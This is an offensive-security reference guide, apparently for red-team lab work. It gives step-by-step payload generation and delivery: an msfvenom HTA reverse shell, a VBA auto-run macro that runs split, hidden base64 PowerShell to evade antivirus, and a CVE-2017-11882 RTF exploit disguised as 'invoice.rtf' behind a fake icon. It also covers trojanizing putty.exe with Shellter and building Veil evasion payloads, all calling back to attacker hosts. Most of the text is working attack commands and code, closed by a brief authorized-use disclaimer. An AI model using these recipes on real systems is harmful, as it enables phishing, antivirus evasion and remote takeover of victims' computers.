# Offensive Security Reference Guide: Payload Generation, Delivery & Tools

> **Purpose:** Generate payloads, deliver them via HTA or Word macros, and establish a reverse shell in an authorized lab environment. Alongside a practical reference guide for three common offensive security tools used in penetration testing and red team engagements.

---

## Table of Contents

1. [Payload Generation & HTA Delivery — Lab Guide](#payload-generation--hta-delivery--lab-guide)
   - [Part 1 — HTA Payload Delivery](#part-1--hta-payload-delivery)
   - [Part 2 — Payload Splitting & Word Macro Execution](#part-2--payload-splitting--word-macro-execution)
   - [Part 3 — RTF Payload & Word Embedding (CVE-2017-11882)](#part-3--rtf-payload--word-embedding-cve-2017-11882)
   - [Key Takeaways](#key-takeaways)
2. [Offensive Security Tools: SearchSploit, Shellter & Veil](#offensive-security-tools-searchsploit-shellter--veil)
   - [SearchSploit](#searchsploit)
   - [Shellter](#shellter)
   - [Veil](#veil)
3. [Disclaimer](#disclaimer)

---

## Payload Generation & HTA Delivery — Lab Guide

### Part 1 — HTA Payload Delivery

**HTA** is a Windows HTML Application executed by `mshta.exe` (not the browser), running with full user privileges — no browser sandbox. Supported scripts: VBScript, JScript, PowerShell. Available on Windows 10/11.

**Generate the payload:**
```bash
sudo msfvenom -p windows/shell_reverse_tcp \
LHOST=<attacker-ip> \
LPORT=<attacker-listener-port> \
-f hta-psh \
-o /var/www/html/file.hta
OptionDescription-p windows/shell_reverse_tcpWindows Reverse TCP shell payloadLHOSTAttacker's callback IPLPORTAttacker's listening port-f hta-pshHTA output with embedded PowerShell-o /var/www/html/file.htaSave to web server rootHosting: The file is accessible at http://<attacker-ip>/file.hta.Victim flow: Clicks link → downloads/opens HTA → allows execution → mshta.exe runs → embedded PowerShell connects back → reverse shell established.Why it still works: Internet Explorer is retired, but mshta.exe and the MSHTML (Trident) engine remain in modern Windows. The browser only downloads the file; execution is done by mshta.exe. Campaigns like DRILLAPP confirm HTA execution is still viable.Microsoft Edge as delivery — why it matters (brief):Modern Microsoft Edge can still deliver HTA files because the execution chain doesn't depend on the browser — it only downloads/launches the file, and mshta.exe + the MSHTML (Trident) engine (still shipped with Windows) do the actual execution. That's why HTA-based attacks remain viable even after Internet Explorer's retirement.Part 2 — Payload Splitting & Word Macro ExecutionConcept: Instead of one long PowerShell command (easy for AV/EDR to signature), split it into ~50-character chunks stored as separate VBA strings. The macro concatenates them at runtime.Splitting example:Pythonpayload = "powershell.exe -nop -w hidden -e aQBlAHgAKABpAHcAcgAgAGgAdAB0AHAA..."
n = 50
for i in range(0, len(payload), n):
    print('Str = Str + "' + payload[i:i+n] + '"')
Macro structure:VBASub AutoOpen()
    test1
End Sub

Sub Document_Open()
    test1
End Sub

Sub test1()
    Dim Str As String
    Str = ""
    Str = Str + "powershell.exe -nop -w hidden -e "
    Str = Str + "EMAVQBhAGcAQBqAE4ANgA4ADQAMQBxAE0AdAA3..."
    Str = Str + "AyWb+RAHQAYgBDAFUAQbDAFUAZABZAGgANgBc..."
    ' Additional fragments...
    CreateObject("Wscript.Shell").Run Str
End Sub
ComponentPurposeAutoOpen / Document_OpenAuto-run when document opens (if macros enabled)test1()Builds the full PowerShell commandStr = Str + "..."Appends each fragmentCreateObject("Wscript.Shell").Run StrExecutes the reconstructed commandParameterDescription-w hiddenHidden PowerShell window-eBase64-encoded contentVictim flow: Opens .docm/.doc → security warning → clicks Enable Content → macro runs → fragments joined → PowerShell executes hidden → reverse shell connects back.Notes:Protected View blocks macro execution until user enables editing.Group Policy often disables macros entirely.Requires user interaction — not a software vulnerability exploit.Splitting reduces simple signature matching but does not guarantee AV/EDR bypass; behavior analysis still detects it.Part 3 — RTF Payload & Word Embedding (CVE-2017-11882)Concept: Generate an RTF exploiting the Office Equation Editor buffer overflow, embed it in a Word document as a disguised OLE icon. Clicking the icon triggers the exploit — no macros required.Generate the RTF:Bashmsfconsole

use exploit/windows/fileformat/office_ms17_11882

set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST <your-ip>
set LPORT <your-port>
set FILENAME invoice.rtf

run
What it does:Exploits CVE-2017-11882, a buffer overflow in Microsoft Office Equation Editor.Targets Office 2007, 2010, 2013, 2016.Produces invoice.rtf containing a malicious OLE object.Embed & disguise:New Word document → Insert → ObjectCreate from File → select invoice.rtfEnable Display as icon → OKRight-click icon → Change Icon → pick a familiar icon (PDF/Word/Image)Victim flow: Opens document → clicks embedded icon → RTF loads → Equation Editor processes it → buffer overflow → payload executes → Meterpreter session.Part 2 vs Part 3:Part 2 (VBA Macro)Part 3 (CVE-2017-11882)Requires Office macrosNo macros requiredUser must enable macrosExploits a software vulnerabilityUses VBA codeUses Equation Editor vulnerabilityMacro warning visibleMay go unnoticedKey TakeawaysHTA runs via mshta.exe with current user privileges — still supported on modern Windows.msfvenom generates HTA payloads wrapping PowerShell reverse shells.Payload splitting hides long commands from simple signatures but not from behavior analysis.VBA macros need user-enabled macros; Protected View and Group Policy can block them.CVE-2017-11882 needs no macros — it exploits the Equation Editor via embedded RTF.All techniques require the victim to interact with the file.Offensive Security Tools: SearchSploit, Shellter & VeilSearchSploitWhat is SearchSploit?SearchSploit is the offline CLI for Exploit-DB. It searches a local database of public exploits, shellcodes, and PoCs based on software name, version, or CVE.Common OptionsOptionDescription-uUpdate local database-mCopy exploit locally-xView exploit-pShow exploit path-tSearch titles only-eExact match--cveSearch by CVE ID--nmapParse Nmap XMLExampleBash# Search for RCE exploit
searchsploit apache rce

# Copy exploit locally
searchsploit -m <EDB-ID>

# Edit exploit to match target
nano <exploit_file>

# Modify:
# - Target IP
# - Port
# - URL/Parameters
# - Credentials (if needed)

# Run exploit
python3 <exploit_file>
ShellterWhat it doesShellter puts harmful code (shellcode) inside a normal Windows program. The program still works, but it also runs the hidden code. It is used to test if antivirus can be fooled.Key CommandsCommandWhat it doesshellterStarts the tool-f <file>Chooses the normal program to modify-p <payload>Chooses the harmful code to inject--lhost / --portSets the address to connect back to--stealthTurns on hiding mode--encodeEncodes the code to hide itExampleBashshellter -f putty.exe -p meterpreter_reverse_tcp --lhost 192.168.1.100 --port 4444 --stealth --encode
This command modifies putty.exe. When someone runs it, the program works normally but also connects back to the address you set.VeilWhat it doesVeil creates harmful files in many languages (PowerShell, Python, C#, Go, etc.). It uses encoding and tricks to help the file avoid antivirus detection.Key CommandsCommandWhat it doesveilStarts the interactive menu-t EvasionChooses the payload tool--list-payloadsShows all available payloads-p <payload>Chooses a specific payload--ip / --portSets the address to connect back to-o <name>Names the output fileExampleBashveil -t Evasion -p powershell/meterpreter/rev_tcp --ip 10.0.0.1 --port 4444 -o my_payload
This creates a PowerShell payload that connects back to 10.0.0.1 on port 4444. The file is saved in /var/lib/veil/output/.DisclaimerThese tools are provided for authorized security testing and educational purposes only. Usage against systems without explicit permission is illegal. The authors assume no liability for misuse.
